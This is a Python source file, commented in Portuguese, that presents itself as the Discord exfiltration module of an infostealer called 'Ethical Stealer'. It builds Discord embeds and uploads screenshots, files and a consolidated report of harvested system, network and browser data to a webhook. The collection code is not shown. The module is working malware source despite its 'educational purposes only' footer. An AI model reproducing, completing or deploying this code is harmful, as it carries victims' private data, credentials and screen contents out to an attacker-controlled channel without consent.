"""
Ethical Stealer - Módulo de Exfiltração para Discord
=====================================================
Gerencia toda a comunicação com webhooks do Discord.
Suporta embeds, anexos de arquivos e botões.
"""

import httpx
import asyncio
from datetime import datetime
from typing import Optional, List, Dict, Any
from pathlib import Path
import json


class DiscordEmbed:
    """Classe construtora para embeds do Discord."""
    
    COLORS = {
        "info": 0x3498db,      # Blue
        "success": 0x2ecc71,   # Green
        "warning": 0xf39c12,   # Orange
        "error": 0xe74c3c,     # Red
        "system": 0x9b59b6,    # Purple
        "network": 0x1abc9c,   # Teal
        "browser": 0xe91e63,   # Pink
        "default": 0x5865F2,   # Discord Blurple
    }
    
    def __init__(self, title: str, color_type: str = "default"):
        self.embed = {
            "title": title,
            "color": self.COLORS.get(color_type, self.COLORS["default"]),
            "timestamp": datetime.utcnow().isoformat(),
            "fields": [],
            "footer": {
                "text": "Ethical Stealer • Apenas para Fins Educacionais"
            }
        }
    
    def set_description(self, description: str) -> "DiscordEmbed":
        self.embed["description"] = description[:4096]
        return self
    
    def add_field(self, name: str, value: str, inline: bool = False) -> "DiscordEmbed":
        if len(self.embed["fields"]) < 25:
            self.embed["fields"].append({
                "name": name[:256],
                "value": value[:1024],
                "inline": inline
            })
        return self
    
    def set_thumbnail(self, url: str) -> "DiscordEmbed":
        self.embed["thumbnail"] = {"url": url}
        return self
    
    def set_image(self, url: str) -> "DiscordEmbed":
        self.embed["image"] = {"url": url}
        return self
    
    def set_author(self, name: str, icon_url: Optional[str] = None) -> "DiscordEmbed":
        self.embed["author"] = {"name": name}
        if icon_url:
            self.embed["author"]["icon_url"] = icon_url
        return self
    
    def build(self) -> Dict[str, Any]:
        return self.embed


class DiscordWebhook:
    """Gerencia operações de webhook do Discord."""
    
    def __init__(self, webhook_url: str, username: str = "Ethical Stealer", 
                 avatar_url: Optional[str] = None):
        self.webhook_url = webhook_url
        self.username = username
        self.avatar_url = avatar_url
        self.client = httpx.AsyncClient(timeout=30.0)
    
    async def send_embed(self, embed: DiscordEmbed, content: Optional[str] = None) -> bool:
        """Envia um único embed para o Discord."""
        payload = {
            "username": self.username,
            "embeds": [embed.build()]
        }
        
        if self.avatar_url:
            payload["avatar_url"] = self.avatar_url
        
        if content:
            payload["content"] = content
        
        try:
            response = await self.client.post(
                self.webhook_url,
                json=payload
            )
            return response.status_code in (200, 204)
        except Exception as e:
            print(f"[!] Webhook error: {e}")
            return False
    
    async def send_embeds(self, embeds: List[DiscordEmbed], content: Optional[str] = None) -> bool:
        """Envia múltiplos embeds (máximo 10 por requisição)."""
        payload = {
            "username": self.username,
            "embeds": [e.build() for e in embeds[:10]]
        }
        
        if self.avatar_url:
            payload["avatar_url"] = self.avatar_url
        
        if content:
            payload["content"] = content
        
        try:
            response = await self.client.post(
                self.webhook_url,
                json=payload
            )
            return response.status_code in (200, 204)
        except Exception as e:
            print(f"[!] Webhook error: {e}")
            return False
    
    async def send_file(self, file_path: Path, embed: Optional[DiscordEmbed] = None,
                        content: Optional[str] = None) -> bool:
        """Envia um anexo de arquivo com embed opcional."""
        if not file_path.exists():
            return False
        
        try:
            files = {
                "file": (file_path.name, open(file_path, "rb"))
            }
            
            payload = {"username": self.username}
            
            if self.avatar_url:
                payload["avatar_url"] = self.avatar_url
            
            if content:
                payload["content"] = content
            
            if embed:
                payload["payload_json"] = json.dumps({
                    "embeds": [embed.build()]
                })
            
            response = await self.client.post(
                self.webhook_url,
                data=payload if not embed else {"payload_json": payload.get("payload_json")},
                files=files
            )
            return response.status_code in (200, 204)
        except Exception as e:
            print(f"[!] File upload error: {e}")
            return False
        finally:
            files["file"][1].close()
    
    async def send_screenshot(self, image_path: Path) -> bool:
        """Envia uma screenshot com embed estilizado."""
        embed = DiscordEmbed("📸 Screenshot Capturada", "info")
        embed.set_description(f"Capturada em `{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}`")
        embed.set_image("attachment://" + image_path.name)
        
        return await self.send_file(image_path, embed)
    
    async def send_consolidated_report(self, txt_path: Path, summary: str) -> bool:
        """Envia o relatório TXT consolidado."""
        embed = DiscordEmbed("📋 Relatório Consolidado", "success")
        embed.set_description(summary)
        embed.add_field("📁 Arquivo", f"`{txt_path.name}`", inline=True)
        embed.add_field("📊 Tamanho", f"`{txt_path.stat().st_size / 1024:.2f} KB`", inline=True)
        
        return await self.send_file(txt_path, embed, "⬇️ **Download do relatório completo:**")
    
    async def close(self):
        """Fecha o cliente HTTP."""
        await self.client.aclose()


def create_embed(title: str, description: str, color_type: str = "default", 
                 fields: Optional[List[tuple]] = None) -> DiscordEmbed:
    """Função auxiliar para criar embeds rapidamente."""
    embed = DiscordEmbed(title, color_type)
    embed.set_description(description)
    
    if fields:
        for name, value, inline in fields:
            embed.add_field(name, value, inline)
    
    return embed
